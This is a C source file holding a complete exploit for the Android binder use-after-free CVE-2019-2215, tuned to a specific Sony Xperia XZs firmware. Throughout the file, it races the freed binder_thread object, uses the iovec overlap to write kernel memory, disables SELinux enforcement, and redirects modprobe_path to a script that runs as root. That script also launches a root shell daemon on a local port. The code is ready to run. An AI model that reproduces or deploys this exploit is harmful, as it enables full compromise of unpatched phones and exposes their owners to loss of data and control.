/*
 * CVE-2019-2215 temporary root for Sony Xperia XZs (SO-03J)
 * firmware 41.2.B.0.227, Linux 3.18.31-perf-gf375602-03370-g9bf9904
 *
 * Based on:
 *   - Project Zero "Bad Binder" PoC by Jann Horn & Maddie Stone
 *   - su98 / su98-memory-kallsyms by Alexander R. Pruss and contributors
 *     (https://github.com/mufidmb38/CVE-2019-2215, kernel-3.18 branch)
 *
 * Differences from the Oreo 3.18.66 (su98) target:
 *   - This Nougat 3.18.31 kernel has the older binder_thread layout:
 *       allocation size 0x128 (kmalloc-512)
 *       wait_queue_head_t wait at offset 0x48
 *       wait.task_list at offset 0x50 (next), 0x58 (prev)
 *     There is no task_struct pointer inside binder_thread.
 *   - KASLR is disabled in this kernel (no CONFIG_RANDOMIZE_BASE), so
 *     selinux_enforcing and modprobe_path live at fixed addresses.
 *
 * Exploit strategy used here:
 *   1. Trigger the binder_thread waitqueue UAF twice with the 0x48 layout.
 *   2. Use the vector-I/O overlap primitive to write 0 to selinux_enforcing.
 *   3. Overwrite modprobe_path with "/data/local/tmp/xzs_root.sh".
 *   4. Execute a file with an unknown binfmt, which makes the kernel run
 *      modprobe_path as uid 0 (init_cred). The script writes a proof file,
 *      runs an optional command script, and installs a setuid helper.
 */

#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/epoll.h>
#include <sys/ioctl.h>
#include <sys/prctl.h>
#include <signal.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

/* ------------------------------------------------------------------ */
/* Target constants (verified from the 41.2.B.0.227 vmlinux image)     */
/* ------------------------------------------------------------------ */

#define KERNEL_RELEASE_EXPECT \
    "3.18.31-perf-gf375602-03370-g9bf9904"

/* Fixed addresses because CONFIG_RANDOMIZE_BASE is not set.          */
#define KERNEL_BASE             0xffffffc000080000ul
#define SYM_SELINUX_ENFORCING   0xffffffc001cc9e94ul
#define SYM_MODPROBE_PATH       0xffffffc001a583b8ul

/* Old (Android 7.1.1 / 3.18.31) binder_thread layout.                 */
#define WAITQUEUE_OFFSET        0x48
#define IOVEC_INDX_FOR_WQ       (WAITQUEUE_OFFSET / 16) /* == 4 */
#define IOVEC_ARRAY_SZ          25  /* 25 * 16 = 400 -> kmalloc-512 */
#define UAF_SPINLOCK            0x10001
#define PAGE_SZ                 0x1000ul

#define BINDER_THREAD_EXIT      0x40046208ul
#define BINDER_SET_MAX_THREADS  0x40046205ul
#define BINDER_WRITE_READ       0xc0306201ul
#define BC_TRANSACTION          0x40406300ul
#define TF_ONE_WAY              0x01

#define RETRIES                 5
#define DELAY_USEC              250000

#define MAX_PATH_LEN            768
static char work_dir[MAX_PATH_LEN] = "/data/local/tmp";
static char script_path[MAX_PATH_LEN];
static char trigger_path[MAX_PATH_LEN];
static char proof_path[MAX_PATH_LEN];
static char cmd_path[MAX_PATH_LEN];
static char rootd_path[MAX_PATH_LEN];

/* Minimal Android 3.18 binder UAPI structures (uapi/linux/android/binder.h). */
struct binder_write_read_318 {
    uint64_t write_size;
    uint64_t write_consumed;
    uint64_t write_buffer;
    uint64_t read_size;
    uint64_t read_consumed;
    uint64_t read_buffer;
};

struct binder_transaction_data_318 {
    union {
        uint32_t handle;
        uint64_t ptr;
    } target;
    uint64_t cookie;
    uint32_t code;
    uint32_t flags;
    int32_t  sender_pid;
    uint32_t sender_euid;
    uint64_t data_size;
    uint64_t offsets_size;
    union {
        struct {
            uint64_t buffer;
            uint64_t offsets;
        } ptr;
        uint8_t buf[8];
    } data;
};

static void message(const char *fmt, ...);
static void die(const char *fmt, ...);

static int quiet = 0;
static int binder_fd = -1;
static int epfd = -1;
static int arm_pending_txn = 1;
static int use_flood = 1;
static pid_t flooder_pid = -1;

/*
 * Android 7.1.1 servicemanager is single-threaded.  Saturating its binder
 * async queue with oneway transactions keeps it busy so that the
 * synchronous transaction we use to arm thread->transaction_stack stays
 * un-replied while we call epoll_ctl(EPOLL_CTL_ADD) and BINDER_THREAD_EXIT.
 */
struct flood_txn {
    uint32_t cmd;
    struct binder_transaction_data_318 tr;
} __attribute__((packed));

static void start_flooder(void)
{
    if (!use_flood)
        return;

    enum { FLOOD_BATCH = 128 };
    int pfd[2];
    if (pipe(pfd))
        die("flooder pipe");

    pid_t p = fork();
    if (p < 0)
        die("fork flooder");
    if (p == 0) {
        close(pfd[0]);
        prctl(PR_SET_PDEATHSIG, SIGKILL);

        int fd = open("/dev/binder", O_RDONLY);
        if (fd < 0)
            _exit(1);

        struct flood_txn *txns = calloc(FLOOD_BATCH, sizeof(*txns));
        if (!txns)
            _exit(1);
        for (int i = 0; i < FLOOD_BATCH; i++) {
            txns[i].cmd = (uint32_t)BC_TRANSACTION;
            txns[i].tr.target.handle = 0; /* servicemanager */
            txns[i].tr.code = 1;          /* GET_SERVICE */
            txns[i].tr.flags = TF_ONE_WAY;
            txns[i].tr.data_size = 0;     /* handler returns -1 quickly */
            txns[i].tr.offsets_size = 0;
        }

        char ready = 'R';
        (void)!write(pfd[1], &ready, 1);

        static uint8_t rbuf[4096];
        for (;;) {
            struct binder_write_read_318 bwr;
            memset(&bwr, 0, sizeof(bwr));
            bwr.write_size = FLOOD_BATCH * sizeof(*txns);
            bwr.write_buffer = (uint64_t)(uintptr_t)txns;
            bwr.read_size = sizeof(rbuf);
            bwr.read_buffer = (uint64_t)(uintptr_t)rbuf;
            ioctl(fd, (unsigned long)BINDER_WRITE_READ, &bwr);
        }
    }

    flooder_pid = p;
    close(pfd[1]);
    char c;
    (void)!read(pfd[0], &c, 1);
    close(pfd[0]);
    usleep(150000); /* let the servicemanager queue build up */
    message("[*] servicemanager flooder started (pid %d)", (int)p);
}

static void stop_flooder(void)
{
    if (flooder_pid > 0) {
        kill(flooder_pid, SIGKILL);
        waitpid(flooder_pid, NULL, 0);
        flooder_pid = -1;
    }
}

static void message(const char *fmt, ...)
{
    if (quiet)
        return;
    va_list ap;
    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    putchar('\n');
}

static void die(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
    fprintf(stderr, ": %s\n", errno ? strerror(errno) : "error");
    exit(1);
}

/*
 * Android 7.1.1 binder_poll() only does poll_wait(&thread->wait) when
 * wait_for_proc_work == false AND binder_has_thread_work() == false.
 * That state is only reachable while this thread has an outstanding
 * synchronous transaction (transaction_stack != NULL, todo empty,
 * return_error == BR_OK, NEED_RETURN clear).
 *
 * Sending a synchronous BC_TRANSACTION to servicemanager (handle 0)
 * and not draining its reply leaves exactly that state, so the
 * following epoll_ctl(EPOLL_CTL_ADD) registers thread->wait in epoll.
 */
static uint8_t sync_rbuf[256];
static uint64_t sync_read_consumed;

static int send_sync_transaction(int fd, uint32_t handle, uint32_t code,
                                 uint32_t flags)
{
    struct {
        uint32_t cmd;
        struct binder_transaction_data_318 tr;
    } __attribute__((packed)) wbuf;
    memset(&wbuf, 0, sizeof(wbuf));
    wbuf.cmd = (uint32_t)BC_TRANSACTION;
    wbuf.tr.target.handle = handle;
    wbuf.tr.code = code;
    wbuf.tr.flags = flags;

    memset(sync_rbuf, 0, sizeof(sync_rbuf));

    struct binder_write_read_318 bwr;
    memset(&bwr, 0, sizeof(bwr));
    bwr.write_size = sizeof(wbuf);
    bwr.write_buffer = (uint64_t)(uintptr_t)&wbuf;
    bwr.read_size = sizeof(sync_rbuf);
    bwr.read_buffer = (uint64_t)(uintptr_t)sync_rbuf;

    int r = ioctl(fd, (unsigned long)BINDER_WRITE_READ, &bwr);
    sync_read_consumed = bwr.read_consumed;
    return r;
}

static unsigned long iovec_size(struct iovec *iov, int n)
{
    unsigned long sum = 0;
    for (int i = 0; i < n; i++)
        sum += iov[i].iov_len;
    return sum;
}

static int read_text_file(const char *path, char *buf, size_t bufsz)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    ssize_t n = read(fd, buf, bufsz - 1);
    close(fd);
    if (n < 0)
        return -1;
    buf[n] = '\0';
    return (int)n;
}

static int write_file(const char *path, const void *data, size_t len, mode_t mode)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (fd < 0)
        return -1;
    const char *p = (const char *)data;
    size_t off = 0;
    while (off < len) {
        ssize_t n = write(fd, p + off, len - off);
        if (n < 0) {
            close(fd);
            return -1;
        }
        off += (size_t)n;
    }
    fchmod(fd, mode);
    close(fd);
    return 0;
}

/* ------------------------------------------------------------------ */
/* Step 1: arbitrary write through the binder_thread UAF               */
/* ------------------------------------------------------------------ */

/*
 * The 0x128-byte binder_thread is freed by BINDER_THREAD_EXIT while the
 * epoll wait entry still points at thread->wait (offset 0x48).  We reclaim
 * the object (kmalloc-512) with a 25-entry iovec array imported by readv().
 *
 * When the child triggers EPOLL_CTL_DEL, remove_wait_queue() -> list_del()
 * writes &thread->wait.task_list (object + 0x50) into the iovec fields that
 * overlap it:
 *
 *   iovec[4].iov_len              at 0x48  (wait.lock, becomes 0x10001)
 *   iovec[5].iov_base             at 0x50  (wait.task_list.next)
 *   iovec[5].iov_len              at 0x58  (wait.task_list.prev)
 *
 * After that, readv() consumes the dummy bytes for iovec[3] and iovec[4],
 * then writes the next pipe bytes through iovec[5] into kernel memory at
 * object + 0x50.  The "second_write_chunk" overwrites iovec[6] and iovec[7]
 * so that the following payload bytes are copied to payloadAddress and the
 * final test value is copied to &testDatum (userspace) as a success check.
 */
static int clobber_data(unsigned long payloadAddress, const void *src,
                        unsigned long payloadLength)
{
    int dummyBufferSize = (UAF_SPINLOCK > PAGE_SZ) ? UAF_SPINLOCK : PAGE_SZ;
    char *dummyBuffer = malloc((size_t)dummyBufferSize);
    if (!dummyBuffer)
        die("allocating dummyBuffer");
    memset(dummyBuffer, 0, (size_t)dummyBufferSize);

    message("PARENT: clobbering 0x%lx (len 0x%lx)", payloadAddress, payloadLength);

    struct epoll_event event = { .events = EPOLLIN };
    int max_threads = 2;
    ioctl(binder_fd, BINDER_SET_MAX_THREADS, &max_threads);

    int arm_ret = 0, arm_errno = 0;
    if (arm_pending_txn) {
        errno = 0;
        arm_ret = send_sync_transaction(binder_fd, 0 /* servicemanager */,
                                        1 /* SVC_MGR_GET_SERVICE */, 0 /* sync */);
        arm_errno = errno;
    }

    /* Keep the window between arming the pending transaction and binder_poll
     * as short as possible: no printing or extra syscalls here. */
    int add_ret = epoll_ctl(epfd, EPOLL_CTL_ADD, binder_fd, &event);
    if (add_ret)
        die("epoll_ctl ADD");

    unsigned long testDatum = 0;
    const unsigned long testValue = 0xABCDDEADBEEF1234ul;

    struct iovec iovec_array[IOVEC_ARRAY_SZ];
    memset(iovec_array, 0, sizeof(iovec_array));

    enum { SECOND_WRITE_CHUNK_IOVEC_ITEMS = 3 };
    unsigned long second_write_chunk[SECOND_WRITE_CHUNK_IOVEC_ITEMS * 2] = {
        (unsigned long)dummyBuffer,                 /* iovec[5].iov_base */
        SECOND_WRITE_CHUNK_IOVEC_ITEMS * 0x10,      /* iovec[5].iov_len  */
        payloadAddress,                             /* iovec[6].iov_base */
        payloadLength,                              /* iovec[6].iov_len  */
        (unsigned long)&testDatum,                  /* iovec[7].iov_base */
        sizeof(testDatum),                          /* iovec[7].iov_len  */
    };

    /* Make (padding + UAF_SPINLOCK + chunk) a multiple of PAGE_SZ. */
    int delta = (int)((UAF_SPINLOCK + sizeof(second_write_chunk)) % PAGE_SZ);
    int paddingSize = delta == 0 ? 0 : (int)PAGE_SZ - delta;

    iovec_array[IOVEC_INDX_FOR_WQ - 1].iov_base = dummyBuffer;
    iovec_array[IOVEC_INDX_FOR_WQ - 1].iov_len  = (size_t)paddingSize;
    iovec_array[IOVEC_INDX_FOR_WQ].iov_base     = dummyBuffer;
    iovec_array[IOVEC_INDX_FOR_WQ].iov_len      = 0; /* wait.lock */
    iovec_array[IOVEC_INDX_FOR_WQ + 1].iov_base = (void *)second_write_chunk;
    iovec_array[IOVEC_INDX_FOR_WQ + 1].iov_len  = sizeof(second_write_chunk);
    iovec_array[IOVEC_INDX_FOR_WQ + 2].iov_base = dummyBuffer;
    iovec_array[IOVEC_INDX_FOR_WQ + 2].iov_len  = UAF_SPINLOCK;
    iovec_array[IOVEC_INDX_FOR_WQ + 3].iov_base = dummyBuffer;
    iovec_array[IOVEC_INDX_FOR_WQ + 3].iov_len  = (size_t)payloadLength;
    iovec_array[IOVEC_INDX_FOR_WQ + 4].iov_base = dummyBuffer;
    iovec_array[IOVEC_INDX_FOR_WQ + 4].iov_len  = sizeof(testDatum);

    unsigned long totalLength = iovec_size(iovec_array, IOVEC_ARRAY_SZ);

    int pipes[2];
    if (pipe(pipes))
        die("pipe");
    if (fcntl(pipes[0], F_SETPIPE_SZ, PAGE_SZ) != (int)PAGE_SZ)
        die("pipe size (read)");
    if (fcntl(pipes[1], F_SETPIPE_SZ, PAGE_SZ) != (int)PAGE_SZ)
        die("pipe size (write)");

    pid_t fork_ret = fork();
    if (fork_ret == -1)
        die("fork");
    if (fork_ret == 0) {
        /* Child: trigger the UAF unlink, then feed the pipe. */
        prctl(PR_SET_PDEATHSIG, SIGKILL);
        usleep(DELAY_USEC);
        errno = 0;
        int dr = epoll_ctl(epfd, EPOLL_CTL_DEL, binder_fd, &event);
        message("CHILD: EPOLL_CTL_DEL -> %d (errno %d)", dr, errno);

        size_t pos = (size_t)paddingSize + UAF_SPINLOCK;
        char *f = malloc(totalLength);
        if (!f)
            _exit(2);
        memset(f, 0, pos);
        memcpy(f + pos, second_write_chunk, sizeof(second_write_chunk));
        pos += sizeof(second_write_chunk);
        memcpy(f + pos, src, (size_t)payloadLength);
        pos += (size_t)payloadLength;
        memcpy(f + pos, &testValue, sizeof(testDatum));
        pos += sizeof(testDatum);

        size_t off = 0;
        while (off < pos) {
            ssize_t n = write(pipes[1], f + off, pos - off);
            if (n < 0) {
                if (errno == EINTR)
                    continue;
                _exit(3);
            }
            off += (size_t)n;
        }
        close(pipes[0]);
        close(pipes[1]);
        _exit(0);
    }

    /* Parent: free binder_thread and immediately block in readv(). */
    errno = 0;
    int ir = ioctl(binder_fd, BINDER_THREAD_EXIT, NULL);
    int ioctl_errno = errno;
    ssize_t b = readv(pipes[0], iovec_array, IOVEC_ARRAY_SZ);

    int status = 0;
    waitpid(fork_ret, &status, 0);

    if (!quiet)
        message("PARENT: arm=%d/%d read_consumed=%lu BINDER_THREAD_EXIT=%d/%d",
                arm_ret, arm_errno, (unsigned long)sync_read_consumed,
                ir, ioctl_errno);

    int ok = (testDatum == testValue);
    if (b != (ssize_t)totalLength)
        ok = 0;
    if (ok)
        message("PARENT: clobber ok (readv=%ld)", (long)b);
    else
        message("PARENT: clobber FAILED (readv=%ld, test=%lx/%lx)",
                (long)b, testDatum, testValue);

    free(dummyBuffer);
    close(pipes[0]);
    close(pipes[1]);
    return ok;
}

static int clobber_data_retry(unsigned long payloadAddress, const void *src,
                              unsigned long payloadLength)
{
    for (int try = 0; try < RETRIES; try++) {
        if (clobber_data(payloadAddress, src, payloadLength))
            return 1;
        message("MAIN: clobber attempt %d failed, retrying", try + 1);
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* Root helper script / modprobe trigger                               */
/* ------------------------------------------------------------------ */

static char root_script[4096];

static void build_root_script(void)
{
    snprintf(root_script, sizeof(root_script),
        "#!/system/bin/sh\n"
        "export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/bin\n"
        "OUT=\"%s\"\n"
        "{\n"
        "  echo '=== xzs temporoot proof ==='\n"
        "  echo -n 'id: '; id\n"
        "  echo -n 'uid: '; id -u\n"
        "  echo -n 'enforce: '; cat /sys/fs/selinux/enforce 2>&1; echo\n"
        "  echo -n 'modprobe: '; cat /proc/sys/kernel/modprobe 2>&1; echo\n"
        "  echo -n 'kernel: '; cat /proc/version\n"
        "  date\n"
        "} > \"$OUT\" 2>&1\n"
        "if [ -f \"%s\" ]; then\n"
        "  echo '=== xzs_root_cmd.sh ===' >> \"$OUT\"\n"
        "  sh \"%s\" >> \"$OUT\" 2>&1\n"
        "fi\n"
        "if [ -x \"%s\" ]; then\n"
        "  \"%s\" </dev/null >/dev/null 2>&1 &\n"
        "  echo 'rootd launch requested' >> \"$OUT\"\n"
        "fi\n"
        "chmod 0666 \"$OUT\" 2>/dev/null\n",
        proof_path, cmd_path, cmd_path, rootd_path, rootd_path);
}

static void init_paths(void)
{
    size_t n = strlen(work_dir);
    while (n > 1 && work_dir[n - 1] == '/')
        work_dir[--n] = '\0';
    snprintf(script_path, sizeof(script_path), "%s/xzs_root.sh", work_dir);
    snprintf(trigger_path, sizeof(trigger_path), "%s/xzs_trigger", work_dir);
    snprintf(proof_path, sizeof(proof_path), "%s/xzs_root_proof.txt", work_dir);
    snprintf(cmd_path, sizeof(cmd_path), "%s/xzs_root_cmd.sh", work_dir);
    snprintf(rootd_path, sizeof(rootd_path), "%s/xzs-rootd", work_dir);
    build_root_script();
}

/* Fallback trigger for app contexts where executing the trigger file is
 * denied by SELinux: request_module("net-pf-%d") via an unsupported
 * socket family. */
static int trigger_modprobe_socket(void)
{
    static const int families[] = { 9, 3, 4, 5, 12, 19, 40 };
    int ok = 0;
    for (unsigned i = 0; i < sizeof(families) / sizeof(families[0]); i++) {
        int s = socket(families[i], SOCK_STREAM, 0);
        if (s >= 0) {
            close(s);
            ok = 1;
        }
    }
    return ok ? 0 : -1;
}

static int trigger_modprobe(const char *trigger_path)
{
    pid_t pid = fork();
    if (pid < 0)
        return -1;
    if (pid == 0) {
        char *argv[] = { (char *)trigger_path, NULL };
        char *envp[] = { "PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/bin", NULL };
        execve(trigger_path, argv, envp);
        _exit(errno == ENOEXEC ? 0 : 111);
    }
    int status = 0;
    waitpid(pid, &status, 0);
    return status;
}

/* ------------------------------------------------------------------ */
/* main                                                                */
/* ------------------------------------------------------------------ */

static void usage(const char *prog)
{
    fprintf(stderr,
        "usage: %s [--dir DIR] [-q] [-s] [-f]\n"
        "  --dir DIR  working directory for script/proof/rootd (default /data/local/tmp)\n"
        "  -q  quiet\n"
        "  -s  stop after setting selinux_enforcing = 0 (safe stage test)\n"
        "  -f  force on an unexpected kernel version\n"
        "  -F  disable servicemanager flooder (debug)\n"
        "  -n  do not arm a pending sync binder transaction (debug)\n", prog);
}

int main(int argc, char **argv)
{
    int stop_after_selinux = 0;
    int force = 0;

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--dir") && i + 1 < argc) {
            snprintf(work_dir, sizeof(work_dir), "%s", argv[++i]);
        } else if (!strcmp(argv[i], "-q"))
            quiet = 1;
        else if (!strcmp(argv[i], "-s"))
            stop_after_selinux = 1;
        else if (!strcmp(argv[i], "-f"))
            force = 1;
        else if (!strcmp(argv[i], "-F"))
            use_flood = 0;
        else if (!strcmp(argv[i], "-n"))
            arm_pending_txn = 0;
        else {
            usage(argv[0]);
            return 2;
        }
    }
    init_paths();

    setbuf(stdout, NULL);
    setbuf(stderr, NULL);

    char version[512] = {0};
    if (read_text_file("/proc/version", version, sizeof(version)) < 0)
        die("reading /proc/version");

    message("[*] CVE-2019-2215 temproot for Xperia XZs SO-03J 41.2.B.0.227");
    message("[*] /proc/version: %s", version);

    if (!strstr(version, KERNEL_RELEASE_EXPECT)) {
        fprintf(stderr, "[-] kernel does not look like %s\n", KERNEL_RELEASE_EXPECT);
        if (!force) {
            fprintf(stderr, "[-] refusing to run without -f\n");
            return 2;
        }
    }

    binder_fd = open("/dev/binder", O_RDONLY);
    if (binder_fd < 0)
        die("open /dev/binder");
    epfd = epoll_create(1000);
    if (epfd < 0)
        die("epoll_create");

    message("[*] waitqueue layout: binder_thread.wait @ 0x%x, task_list @ 0x%x",
            WAITQUEUE_OFFSET, WAITQUEUE_OFFSET + 8);

    if (use_flood && arm_pending_txn)
        start_flooder();

    /* ---- Stage 1: disable SELinux enforcing ---- */
    unsigned int zero = 0;
    message("[*] stage 1: selinux_enforcing = 0 (0x%lx)", SYM_SELINUX_ENFORCING);
    if (!clobber_data_retry(SYM_SELINUX_ENFORCING, &zero, sizeof(zero))) {
        stop_flooder();
        die("failed to zero selinux_enforcing");
    }

    char enforce[32] = {0};
    if (read_text_file("/sys/fs/selinux/enforce", enforce, sizeof(enforce)) >= 0)
        message("[+] /sys/fs/selinux/enforce = %s", enforce);

    if (stop_after_selinux) {
        stop_flooder();
        message("[+] stage 1 done (stopping as requested)");
        return 0;
    }

    /* ---- Persist script + trigger file ---- */
    if (write_file(script_path, root_script, strlen(root_script), 0755))
        die("writing %s", script_path);

    const unsigned char bad_magic[4] = { 0xff, 0xff, 0xff, 0xff };
    if (write_file(trigger_path, bad_magic, sizeof(bad_magic), 0755))
        die("writing %s", trigger_path);

    unlink(proof_path);

    /* ---- Stage 2: redirect modprobe_path to our root script ---- */
    message("[*] stage 2: modprobe_path = \"%s\" (0x%lx)",
            script_path, SYM_MODPROBE_PATH);
    if (!clobber_data_retry(SYM_MODPROBE_PATH, script_path,
                            strlen(script_path) + 1)) {
        stop_flooder();
        die("failed to overwrite modprobe_path");
    }

    /* The flooder is no longer needed once both writes are done. */
    stop_flooder();

    char modprobe[300] = {0};
    if (read_text_file("/proc/sys/kernel/modprobe", modprobe, sizeof(modprobe)) >= 0) {
        /* strip trailing newline */
        char *nl = strchr(modprobe, '\n');
        if (nl)
            *nl = '\0';
        message("[+] /proc/sys/kernel/modprobe = %s", modprobe);
    }

    /* ---- Stage 3: execute unknown binfmt to invoke modprobe helper ---- */
    message("[*] stage 3: triggering request_module via unknown binfmt");
    int tstatus = trigger_modprobe(trigger_path);
    if (tstatus != 0) {
        message("[*] exec trigger failed (status 0x%x), using socket trigger", tstatus);
        trigger_modprobe_socket();
    }

    /* Wait a moment, then print the proof written by the root script. */
    for (int i = 0; i < 30; i++) {
        if (access(proof_path, R_OK) == 0)
            break;
        usleep(100000);
    }

    char proof[8192] = {0};
    if (read_text_file(proof_path, proof, sizeof(proof)) < 0) {
        fprintf(stderr, "[-] no proof file at %s (root helper did not run?)\n",
                proof_path);
        return 1;
    }

    printf("[+] root helper proof:\n%s\n", proof);

    if (access(rootd_path, X_OK) == 0)
        message("[+] root shell daemon launched on 127.0.0.1:31337");

    message("[+] done; temporary root is active until reboot");
    return 0;
}
